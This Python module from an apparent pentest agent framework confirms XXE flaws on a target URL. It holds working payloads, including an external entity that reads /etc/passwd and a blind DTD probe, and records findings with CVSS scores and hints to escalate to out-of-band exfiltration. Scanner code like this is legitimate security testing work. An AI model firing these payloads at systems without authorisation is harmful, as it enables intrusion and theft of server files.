"""xxe_oob_cascade — confirm XXE via 3-method cascade in code.

Methods (in order):
  1. internal_entity — `<!DOCTYPE foo [<!ENTITY a "hh-marker">]><root>&a;</root>`
                       confirmed echo → parser accepts entities (low signal)
  2. external_file   — `<!DOCTYPE foo [<!ENTITY a SYSTEM "file:///etc/passwd">]>`
                       /etc/passwd content returned → critical (CVSS 9.4)
  3. blind_boolean   — flip parser by sending a malformed DTD; differing
                       status code or body length implies the entity is
                       being expanded (medium severity, CVSS 5.4)

OOB exfil via a remote DTD is a planned extension (requires an
operator-controlled HTTP listener with logging) and is left for the
next sprint.

Args (StepContext.args):
  target  — URL accepting XML POST (typically Content-Type: application/xml)
  vector  — short label for the endpoint, e.g. 'order_xml'
"""
import re
from dataclasses import dataclass
from typing import Final

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._finding import (
    EvidenceError,
    http_status_from,
    validate_finding,
)
from hellhound.agent.engine_steps._result import StepResult
from hellhound.vault.schema import (
    Evidence,
    Finding,
    HttpRequestEvidence,
    ObservationEvidence,
)

_PASSWD_MARKER: Final = "root:x:0:0:"
_INTERNAL_MARKER: Final = "HH-XXE-MARKER"

_INTERNAL_ENTITY_PAYLOAD: Final = (
    '<?xml version="1.0"?>'
    f'<!DOCTYPE foo [<!ENTITY a "{_INTERNAL_MARKER}">]>'
    '<root><name>&a;</name></root>'
)

_EXTERNAL_FILE_PAYLOAD: Final = (
    '<?xml version="1.0"?>'
    '<!DOCTYPE foo [<!ENTITY a SYSTEM "file:///etc/passwd">]>'
    '<root><name>&a;</name></root>'
)

# A deliberately-malformed DTD reference that should ONLY change the
# response if the parser actually resolves entities. Reasonable
# parsers either ignore it (no change) or reject it (status diff).
_MALFORMED_DTD_PAYLOAD: Final = (
    '<?xml version="1.0"?>'
    '<!DOCTYPE foo SYSTEM "http://127.0.0.1:0/this-port-is-closed.dtd">'
    '<root><name>x</name></root>'
)

_BENIGN_PAYLOAD: Final = (
    '<?xml version="1.0"?>'
    '<root><name>baseline</name></root>'
)


@dataclass(frozen=True)
class _CascadeAttempt:
    method: str
    payload: str
    evidence_text: str
    succeeded: bool
    severity: float = 0.0
    # Raw curl -i response that proves this attempt (the body the marker was
    # found in / the probe response that differed). Used to recover the REAL
    # HTTP status for the finding's HttpRequestEvidence — never fabricated.
    response_stdout: str = ""


def _resp_body(stdout: str) -> str:
    if "\r\n\r\n" in stdout:
        return stdout.split("\r\n\r\n", 1)[1]
    if "\n\n" in stdout:
        return stdout.split("\n\n", 1)[1]
    return stdout


def _resp_status(stdout: str) -> int | None:
    m = re.match(r"HTTP/[\d.]+\s+(\d{3})", stdout or "")
    return int(m.group(1)) if m else None


def _post_xml(
    ctx: StepContext, target: str, payload: str,
) -> tuple[int | None, str, str]:
    """Helper: POST a payload as application/xml, return (status, body, stdout).

    ``stdout`` is the raw curl ``-i`` response, kept so the confirming method
    can attach the REAL HTTP status to its finding instead of a placeholder.
    """
    resp = ctx.http(
        "POST", target,
        headers={"Content-Type": "application/xml"},
        data=payload,
        timeout=8,
    )
    stdout = resp.stdout or ""
    return _resp_status(stdout), _resp_body(stdout), stdout


def _method_internal_entity(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Inject an internal entity; positive if the marker is echoed back."""
    _, body, stdout = _post_xml(ctx, target, _INTERNAL_ENTITY_PAYLOAD)
    if _INTERNAL_MARKER in body:
        return _CascadeAttempt(
            method="internal_entity",
            payload=_INTERNAL_ENTITY_PAYLOAD,
            evidence_text=f"internal entity '{_INTERNAL_MARKER}' echoed in response",
            succeeded=True,
            severity=5.4,
            response_stdout=stdout,
        )
    return None


def _method_external_file(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """File read via external entity; positive if /etc/passwd shows up."""
    _, body, stdout = _post_xml(ctx, target, _EXTERNAL_FILE_PAYLOAD)
    if _PASSWD_MARKER in body:
        start = body.index(_PASSWD_MARKER)
        snippet = body[start : start + 200]
        return _CascadeAttempt(
            method="external_file",
            payload=_EXTERNAL_FILE_PAYLOAD,
            evidence_text=f"file:///etc/passwd returned: {snippet}",
            succeeded=True,
            severity=9.4,
            response_stdout=stdout,
        )
    return None


# XML/DTD parser-error language. A status/body diff only counts as blind XXE
# if the malformed DTD actually elicited a PARSE error — otherwise a benign
# 5xx, a load-balancer hiccup or request-id variation reads as a false hit.
_DTD_PARSE_SIGNAL_RE = re.compile(
    r"(?:not[\s-]?well[\s-]?formed|xml\s*pars|\bdtd\b|doctype|"
    r"undefined entity|external entity|entity[^\n]{0,40}not|parse[ ]?error|"
    r"parser error|xmlexception|saxparse|lxml|expat)",
    re.IGNORECASE,
)


def _method_blind_boolean(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Compare a benign POST to a malformed-DTD POST. A difference only counts
    as blind XXE when the probe response also shows the DTD was PARSED (an
    XML/DTD parser-error signature) — a bare status/body diff is too noisy."""
    baseline_status, baseline_body, _ = _post_xml(ctx, target, _BENIGN_PAYLOAD)
    probe_status, probe_body, probe_stdout = _post_xml(
        ctx, target, _MALFORMED_DTD_PAYLOAD,
    )

    # Gate on positive evidence the malformed DTD was processed. Without it we
    # do not confirm — the stronger external_file / internal_entity methods
    # already cover non-erroring blind XXE.
    parse_sig = _DTD_PARSE_SIGNAL_RE.search(probe_body)
    if not parse_sig:
        return None

    status_diff = baseline_status != probe_status and probe_status is not None
    diff = abs(len(probe_body) - len(baseline_body))
    body_diff = diff > 500 or (
        len(baseline_body) > 0 and diff / max(len(baseline_body), 1) > 1.0
    )
    if status_diff or body_diff:
        return _CascadeAttempt(
            method="blind_boolean",
            payload=_MALFORMED_DTD_PAYLOAD,
            evidence_text=(
                f"DTD parse-error signature '{parse_sig.group(0)}' + "
                f"status baseline={baseline_status}/probe={probe_status}, "
                f"body {len(baseline_body)}B/{len(probe_body)}B "
                f"— parser is resolving the DTD"
            ),
            succeeded=True,
            severity=5.4,
            response_stdout=probe_stdout,
        )
    return None


def _extract_host(url: str) -> str:
    m = re.match(r"https?://([^:/]+)", url)
    return m.group(1) if m else "unknown"


def _extract_port(url: str) -> int:
    m = re.match(r"https?://[^:/]+:(\d+)", url)
    if m:
        return int(m.group(1))
    return 443 if url.startswith("https://") else 80


_CVSS_VECTORS: Final[dict[float, str]] = {
    9.4: "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:L",   # file read confirmed
    5.4: "AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:L",   # entity resolution / blind
}


@register_step(
    name="xxe_oob_cascade",
    description=(
        "Confirm XXE via 3-method cascade: internal entity echo, "
        "external file read (file:///etc/passwd), and blind-boolean DTD "
        "probe. Args: target (URL accepting XML POST), vector "
        "(short endpoint label)."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target": {"type": "string"},
            "vector": {"type": "string"},
        },
        "required": ["target", "vector"],
    },
    default_timeout_s=90,
)
def step_xxe_oob_cascade(ctx: StepContext) -> StepResult:
    """Cascade through 3 XXE confirmation methods; return on first positive."""
    target = str(ctx.args.get("target", ""))
    vector = str(ctx.args.get("vector", ""))
    if not target or not vector:
        return StepResult(passed=False, message="target and vector required")

    methods = (
        _method_external_file,   # highest impact first
        _method_internal_entity,
        _method_blind_boolean,
    )
    tried: list[str] = []
    for fn in methods:
        try:
            attempt = fn(ctx, target=target, vector=vector)
        except Exception as exc:
            tried.append(f"{fn.__name__}:crashed({exc})")
            continue
        if attempt is None:
            tried.append(fn.__name__.replace("_method_", ""))
            continue
        if not attempt.succeeded:
            tried.append(attempt.method)
            continue

        cvss = attempt.severity
        cvss_vector = _CVSS_VECTORS.get(cvss, "AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N")
        # The confirmation is HTTP-based: parse the REAL status from the curl -i
        # response that proved this attempt. None (no status line captured) keeps
        # the finding from passing validate_finding instead of fabricating 200.
        real_status = http_status_from(attempt.response_stdout)
        evidence: list[Evidence] = [
            ObservationEvidence(text=f"{attempt.method}: {attempt.evidence_text}"),
            HttpRequestEvidence(
                method="POST",
                url=target,
                status=real_status,
                excerpt=attempt.evidence_text[:200],
            ),
        ]
        try:
            finding = validate_finding(Finding(
                id=ctx.vault.next_finding_id(),
                title=f"XXE on {vector} ({_extract_host(target)})",
                host=_extract_host(target),
                port=_extract_port(target),
                cvss=cvss,
                cwe="CWE-611",
                cvss_vector=cvss_vector,
                status="confirmed",
                evidence=evidence,
            ))
        except EvidenceError as exc:
            # No reproducible HTTP status captured → not a defensible
            # confirmation. Record the failed attempt and try the next method.
            tried.append(f"{attempt.method}:unverifiable({exc})")
            continue
        slug = re.sub(r"[^a-z0-9]+", "-", vector.lower()).strip("-")
        ctx.vault.write_note(
            path=f"findings/{finding.id}-xxe-{slug}.md",
            model=finding,
            body=(
                f"# {finding.title}\n\n"
                f"Confirmed via `{attempt.method}` method (CVSS {cvss:.1f}).\n\n"
                f"## Payload\n```xml\n{attempt.payload}\n```\n\n"
                f"## Evidence\n```\n{attempt.evidence_text[:500]}\n```\n"
            ),
        )
        next_hint = (
            "escalate file read to SSRF / OOB exfil for richer data"
            if cvss >= 9.0
            else "attempt external-DTD OOB exfil to confirm file read"
        )
        return StepResult(
            passed=True,
            evidence=evidence,
            message=f"confirmed via {attempt.method} (CVSS {cvss:.1f})",
            finding_id=finding.id,
            next_hint=next_hint,
        )

    return StepResult(
        passed=False,
        message=f"all 3 XXE methods failed; tried {tried}",
    )
